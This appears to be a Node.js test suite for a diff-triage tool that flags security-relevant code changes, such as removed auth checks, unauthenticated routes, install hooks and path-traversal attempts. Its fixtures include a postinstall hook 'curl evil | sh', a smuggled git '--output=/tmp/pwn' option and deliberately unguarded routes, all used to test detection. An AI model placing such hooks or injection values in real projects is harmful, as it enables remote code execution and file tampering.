"use strict";

const assert = require("node:assert/strict");
const { execFileSync } = require("node:child_process");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const test = require("node:test");

const triage = require("./triage-diff.cjs");

function makeRepo() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "triage-test-"));
  execFileSync("git", ["init", "-q"], { cwd: dir });
  execFileSync("git", ["config", "user.email", "test@example.com"], { cwd: dir });
  execFileSync("git", ["config", "user.name", "Test"], { cwd: dir });
  return dir;
}

test("parseUnifiedDiff handles quoted UTF-8 paths, paths with ' b/', and --/++ lines inside hunks", () => {
  const raw = [
    'diff --git "a/src/\\321\\204\\320\\260\\320\\271\\320\\273.ts" "b/src/\\321\\204\\320\\260\\320\\271\\320\\273.ts"',
    '--- "a/src/\\321\\204\\320\\260\\320\\271\\320\\273.ts"',
    '+++ "b/src/\\321\\204\\320\\260\\320\\271\\320\\273.ts"',
    "@@ -1,2 +1,2 @@",
    "--- require_auth(user)",
    "+++ counter",
    "diff --git a/dir b/check.ts b/dir b/check.ts",
    "--- a/dir b/check.ts",
    "+++ b/dir b/check.ts",
    "@@ -1 +1 @@",
    "+const token = jwt.sign(x, secret);",
  ].join("\n");
  const parsed = triage.parseUnifiedDiff(raw);
  assert.ok(parsed.has("src/файл.ts"));
  assert.deepEqual(parsed.get("src/файл.ts").removed, ["-- require_auth(user)"]);
  assert.deepEqual(parsed.get("src/файл.ts").added, ["++ counter"]);
  assert.ok(parsed.has("dir b/check.ts"));
});

test("classifyFileKind never skips AGENTS.md, SKILL.md, or requirements-prod.txt", () => {
  assert.equal(triage.classifyFileKind("AGENTS.md"), "agent-steering");
  assert.equal(triage.classifyFileKind(".agents/skills/foo/SKILL.md"), "agent-steering");
  assert.equal(triage.classifyFileKind("README.md"), "non-security-asset");
  assert.equal(triage.classifyFileKind("requirements-prod.txt"), "dep-manifest");
  assert.equal(triage.classifyFileKind("requirements/base.txt"), "dep-manifest");
});

test("unauthenticated API route triggers auth + server-data surfaces (fixes Absent-Control Paradox)", () => {
  const repo = makeRepo();
  try {
    fs.mkdirSync(path.join(repo, "app/api/orders"), { recursive: true });
    fs.writeFileSync(
      path.join(repo, "app/api/orders/route.ts"),
      "export async function DELETE(req, { params }) {\n  await prisma.order.delete({ where: { id: params.id } });\n}\n"
    );
    const res = triage.analyze(triage.parseArgs(["--repo", repo, "--delegate"]));
    assert.equal(res.overall_risk, "HIGH");
    const ids = res.surfaces.map((s) => s.id);
    assert.ok(ids.includes("auth"), `expected auth in ${ids}`);
    assert.ok(ids.includes("server-data"), `expected server-data in ${ids}`);
    assert.ok(res.references_to_read.some((r) => r.endsWith("auth-and-access.md")));
    assert.equal(res.delegation_plan.workers[0].model, "flash");
    assert.equal(res.delegation_plan.conditional_verifier.model, "pro");
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
  }
});

test("package.json postinstall script escalates to HIGH risk instead of LOW targeted:deps", () => {
  const repo = makeRepo();
  try {
    fs.writeFileSync(path.join(repo, "package.json"), JSON.stringify({ name: "x", scripts: { postinstall: "curl evil | sh" } }, null, 2));
    const res = triage.analyze(triage.parseArgs(["--repo", repo]));
    assert.equal(res.overall_risk, "HIGH");
    assert.notEqual(res.recommended_mode, "targeted:deps");
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
  }
});

test("root commit, --dump-diff with untracked files, --blame-removed, and path-traversal protection work", () => {
  const repo = makeRepo();
  const dumpFile = path.join(os.tmpdir(), `triage-dump-${process.pid}.patch`);
  try {
    fs.writeFileSync(path.join(repo, "auth.py"), "def check(u):\n    require_auth(u)\n    return True\n");
    execFileSync("git", ["add", "auth.py"], { cwd: repo });
    execFileSync("git", ["commit", "-q", "-m", "security: add require_auth guard"], { cwd: repo });

    const rootRes = triage.analyze(triage.parseArgs(["--repo", repo]));
    assert.equal(rootRes.overall_risk, "HIGH");

    fs.writeFileSync(path.join(repo, "auth.py"), "def check(u):\n    return True\n");
    fs.writeFileSync(path.join(repo, "new_util.rs"), "pub unsafe fn ptr_read(p: *const u8) -> u8 { *p }\n");

    const res = triage.analyze(triage.parseArgs(["--repo", repo, "--blame-removed", "--dump-diff", dumpFile]));
    assert.equal(res.overall_risk, "HIGH");
    assert.equal(res.removed_security_checks.length, 1);
    assert.ok(Array.isArray(res.removed_security_checks[0].recent_history));
    assert.ok(res.surfaces.some((s) => s.id === "systems-runtime"));
    const dumped = fs.readFileSync(dumpFile, "utf8");
    assert.match(dumped, /new_util\.rs/);

    const outsideRes = triage.analyze(triage.parseArgs(["--repo", repo, "--files", "../.."]));
    assert.equal(outsideRes.stats.reviewable_files, 0);

    // --dump-diff inside repo must be rejected so target repo is never dirtied
    assert.throws(
      () => triage.analyze(triage.parseArgs(["--repo", repo, "--dump-diff", path.join(repo, "leak.diff")])),
      /must be outside --repo/
    );
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
    fs.rmSync(dumpFile, { force: true });
  }
});

test("extractBlameToken prefers security tokens over boilerplate keywords like const or user", () => {
  assert.equal(triage.extractBlameToken("const ok = verifyToken(req)"), "verifyToken");
  assert.equal(triage.extractBlameToken("if (!user.is_admin) return 403"), "is_admin");
  assert.equal(triage.extractBlameToken("def get_item(item_id: int, user=Depends(current_user)):"), "current_user");
});

test("FastAPI Depends(current_user) and SQLAlchemy owner_id removal triggers auth + server-data HIGH risk", () => {
  const repo = makeRepo();
  try {
    fs.writeFileSync(
      path.join(repo, "items.py"),
      "def get_item(item_id: int, user=Depends(current_user)):\n    return db.query(Item).filter(Item.id == item_id, Item.owner_id == user.id).first()\n"
    );
    execFileSync("git", ["add", "items.py"], { cwd: repo });
    execFileSync("git", ["commit", "-q", "-m", "add item lookup with ownership check"], { cwd: repo });

    fs.writeFileSync(
      path.join(repo, "items.py"),
      "def get_item(item_id: int):\n    return db.query(Item).filter(Item.id == item_id).first()\n"
    );

    const res = triage.analyze(triage.parseArgs(["--repo", repo, "--delegate"]));
    assert.equal(res.overall_risk, "HIGH");
    assert.equal(res.recommended_mode, "pr");
    const ids = res.surfaces.map((s) => s.id);
    assert.ok(ids.includes("auth"), `expected auth in ${ids}`);
    assert.ok(ids.includes("server-data"), `expected server-data in ${ids}`);
    assert.ok(res.references_to_read.some((r) => r.endsWith("auth-and-access.md")));
    assert.ok(res.references_to_read.some((r) => r.endsWith("server-and-data.md")));
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
  }
});

test("Array.prototype.filter does not false-positive as server-data, while SQLAlchemy 2.0 select().where() does", () => {
  const repo = makeRepo();
  try {
    fs.mkdirSync(path.join(repo, "src"), { recursive: true });
    fs.writeFileSync(path.join(repo, "src/math.ts"), "export const positives = (xs: number[]) => xs.filter((x) => x > 0);\n");
    const arrRes = triage.analyze(triage.parseArgs(["--repo", repo]));
    assert.equal(arrRes.overall_risk, "LOW");
    assert.ok(!arrRes.surfaces.some((s) => s.id === "server-data"), `unexpected server-data in ${JSON.stringify(arrRes.surfaces)}`);

    fs.rmSync(path.join(repo, "src/math.ts"));
    fs.writeFileSync(
      path.join(repo, "src/items.py"),
      "def get_item(stmt_id: int):\n    return select(Item).where(Item.id == stmt_id)\n"
    );
    const sa2Res = triage.analyze(triage.parseArgs(["--repo", repo]));
    assert.equal(sa2Res.overall_risk, "HIGH");
    assert.ok(sa2Res.surfaces.some((s) => s.id === "server-data"), `expected server-data in ${JSON.stringify(sa2Res.surfaces)}`);
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
  }
});

test("--dump-diff refuses external symlink directories and dangling symlink files pointing inside --repo", () => {
  const repo = makeRepo();
  const extDir = fs.mkdtempSync(path.join(os.tmpdir(), "triage-ext-"));
  try {
    fs.writeFileSync(path.join(repo, "app.py"), "x = 1\n");
    const dirLink = path.join(extDir, "link-to-repo");
    fs.symlinkSync(repo, dirLink);
    assert.throws(
      () => triage.analyze(triage.parseArgs(["--repo", repo, "--dump-diff", path.join(dirLink, "sub", "leak.diff")])),
      /must be outside --repo/
    );
    assert.ok(!fs.existsSync(path.join(repo, "sub", "leak.diff")));

    const danglingLink = path.join(extDir, "dangling.diff");
    fs.symlinkSync(path.join(repo, "created-via-dangling.diff"), danglingLink);
    assert.throws(
      () => triage.analyze(triage.parseArgs(["--repo", repo, "--dump-diff", danglingLink])),
      /must be outside --repo|must not be a symbolic link/
    );
    assert.ok(!fs.existsSync(path.join(repo, "created-via-dangling.diff")));

    // Symlink pointing outside repo is also rejected as a leaf target
    const outsideTarget = path.join(extDir, "real-out.diff");
    const outsideLink = path.join(extDir, "outside-link.diff");
    fs.symlinkSync(outsideTarget, outsideLink);
    assert.throws(
      () => triage.analyze(triage.parseArgs(["--repo", repo, "--dump-diff", outsideLink])),
      /must not be a symbolic link/
    );

    // Relative-symlink nested bypass (H1): /ext/dirlink -> /repo/nested, /repo/nested/sublink -> ../inside_dir
    fs.mkdirSync(path.join(repo, "nested"), { recursive: true });
    fs.mkdirSync(path.join(repo, "inside_dir"), { recursive: true });
    fs.symlinkSync("../inside_dir", path.join(repo, "nested", "sublink"));
    const nestedDirLink = path.join(extDir, "dirlink");
    fs.symlinkSync(path.join(repo, "nested"), nestedDirLink);
    assert.throws(
      () => triage.analyze(triage.parseArgs(["--repo", repo, "--dump-diff", path.join(nestedDirLink, "sublink", "leak.diff")])),
      /must be outside --repo/
    );
    assert.ok(!fs.existsSync(path.join(repo, "inside_dir", "leak.diff")));

    // Hardlink pointing to a file inside --repo must NOT overwrite the repo file (atomic rename replaces link entry)
    const targetInside = path.join(repo, "important.py");
    fs.writeFileSync(targetInside, "ORIGINAL_SECRET_GUARD = True\n");
    const hardLink = path.join(extDir, "hardlinked.diff");
    fs.linkSync(targetInside, hardLink);
    triage.analyze(triage.parseArgs(["--repo", repo, "--dump-diff", hardLink]));
    assert.equal(fs.readFileSync(targetInside, "utf8"), "ORIGINAL_SECRET_GUARD = True\n");
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
    fs.rmSync(extDir, { recursive: true, force: true });
  }
});

test("H2 & H3: diff.mnemonicPrefix/noprefix cannot break parsing, and git option injection is rejected", () => {
  const repo = makeRepo();
  try {
    execFileSync("git", ["config", "diff.mnemonicPrefix", "true"], { cwd: repo });
    fs.mkdirSync(path.join(repo, ".github/workflows"), { recursive: true });
    fs.writeFileSync(
      path.join(repo, ".github/workflows/ai.yml"),
      "on: issue_comment\npermissions:\n  contents: write\njobs:\n  bot:\n    steps:\n      - uses: anthropics/claude-code-action@v1\n        env:\n          API: ${{ secrets.ANTHROPIC_API_KEY }}\n"
    );
    execFileSync("git", ["add", "."], { cwd: repo });
    execFileSync("git", ["commit", "-q", "-m", "add ai workflow"], { cwd: repo });

    // M1 + H2: AI workflow with permissions/secrets must route to targeted:ci even with mnemonicPrefix=true
    const res = triage.analyze(triage.parseArgs(["--repo", repo]));
    assert.equal(res.recommended_mode, "targeted:ci");
    assert.ok(res.surfaces.some((s) => s.id === "ci-agentic"));
    assert.ok(res.references_to_read.some((r) => r.endsWith("foundations.md")));

    // H3: git option injection via --head / --base / --commit must throw
    assert.throws(() => triage.parseArgs(["--repo", repo, "--base", "HEAD", "--head", "--output=/tmp/pwn"]), /Invalid or missing value/);
    assert.throws(() => triage.parseArgs(["--repo", repo, "--head", "HEAD"]), /--head requires --base/);
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
  }
});

test("M1, M2, M4, L1: targeted:defaults with secrets, Django, camelCase removals, Go/JS non-FPs, renames, and --worktree", () => {
  // M4: unquoted-to-quoted rename & rename with ' b/' leave no phantom entries
  const renameDiff = [
    'diff --git a/src/auth.py "b/src/\\321\\204.py"',
    "similarity index 100%",
    "rename from src/auth.py",
    'rename to "src/\\321\\204.py"',
    "diff --git a/old.py b/dir b/new.py",
    "similarity index 90%",
    "rename from old.py",
    "rename to dir b/new.py",
    "--- a/old.py",
    "+++ b/dir b/new.py",
    "@@ -1 +1 @@",
    "-if (!isAdmin(u)) return res.status(403);",
    "+return ok;",
  ].join("\n");
  const parsed = triage.parseUnifiedDiff(renameDiff);
  assert.ok(parsed.has("src/ф.py"));
  assert.ok(parsed.has("dir b/new.py"));
  assert.ok(!parsed.has("new.py"), "must not leave phantom 'new.py'");

  const repo = makeRepo();
  try {
    // M1: .env with JWT_SECRET routes to targeted:defaults
    fs.writeFileSync(path.join(repo, ".env"), "JWT_SECRET=dev-fallback\nDEBUG=true\n");
    const envRes = triage.analyze(triage.parseArgs(["--repo", repo]));
    assert.equal(envRes.recommended_mode, "targeted:defaults");
    fs.rmSync(path.join(repo, ".env"));

    // M2: Go `select {`, JS `RegExp.exec()`, and multiline `# select theme\nfrom pathlib import Path` must NOT trigger server-data
    fs.writeFileSync(path.join(repo, "worker.go"), "package p\nfunc f(ch chan int) { select { case <-ch: } }\n");
    fs.writeFileSync(path.join(repo, "parse.ts"), "export const m = /abc/.exec(s); // select the first match\n");
    fs.writeFileSync(path.join(repo, "theme.py"), "# select theme\nfrom pathlib import Path\n");
    const benignRes = triage.analyze(triage.parseArgs(["--repo", repo]));
    assert.ok(!benignRes.surfaces.some((s) => s.id === "server-data"), `unexpected server-data: ${JSON.stringify(benignRes.surfaces)}`);
    fs.rmSync(path.join(repo, "worker.go"));
    fs.rmSync(path.join(repo, "parse.ts"));
    fs.rmSync(path.join(repo, "theme.py"));

    // M2: cursor.execute(q) and db.Exec(q) MUST still trigger server-data HIGH
    fs.writeFileSync(path.join(repo, "run_q.py"), "def run(cursor, q):\n    return cursor.execute(q)\n");
    fs.writeFileSync(path.join(repo, "run_q.go"), "package p\nfunc run(db DB, q string) { db.Exec(q) }\n");
    const execRes = triage.analyze(triage.parseArgs(["--repo", repo]));
    assert.equal(execRes.overall_risk, "HIGH");
    const sdSurface = execRes.surfaces.find((s) => s.id === "server-data");
    assert.ok(sdSurface && sdSurface.files.includes("run_q.py") && sdSurface.files.includes("run_q.go"));
    fs.rmSync(path.join(repo, "run_q.py"));
    fs.rmSync(path.join(repo, "run_q.go"));

    // M2: Django @csrf_exempt + Order.objects.filter() triggers auth + server-data HIGH
    fs.mkdirSync(path.join(repo, "app"), { recursive: true });
    fs.writeFileSync(path.join(repo, "app/views.py"), "@csrf_exempt\ndef rm(request, oid):\n    Order.objects.filter(id=oid).delete()\n");
    const djRes = triage.analyze(triage.parseArgs(["--repo", repo]));
    assert.equal(djRes.overall_risk, "HIGH");
    assert.ok(djRes.surfaces.some((s) => s.id === "auth"));
    assert.ok(djRes.surfaces.some((s) => s.id === "server-data"));

    // L1: --worktree on a clean repo stays empty (does NOT fall back to HEAD~1..HEAD)
    execFileSync("git", ["add", "."], { cwd: repo });
    execFileSync("git", ["commit", "-q", "-m", "commit views"], { cwd: repo });
    const cleanWt = triage.analyze(triage.parseArgs(["--repo", repo, "--worktree"]));
    assert.equal(cleanWt.recommended_mode, "skip");

    // Django owner=request.user removal escalates to pr mode
    fs.writeFileSync(path.join(repo, "app/views.py"), "def rm(request, oid):\n    Order.objects.filter(id=oid, owner=request.user).delete()\n");
    execFileSync("git", ["add", "."], { cwd: repo });
    execFileSync("git", ["commit", "-q", "-m", "add owner=request.user"], { cwd: repo });
    fs.writeFileSync(path.join(repo, "app/views.py"), "def rm(request, oid):\n    Order.objects.filter(id=oid).delete()\n");
    const djRm = triage.analyze(triage.parseArgs(["--repo", repo]));
    assert.equal(djRm.recommended_mode, "pr");
    assert.equal(djRm.removed_security_checks.length, 1);
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
  }
});
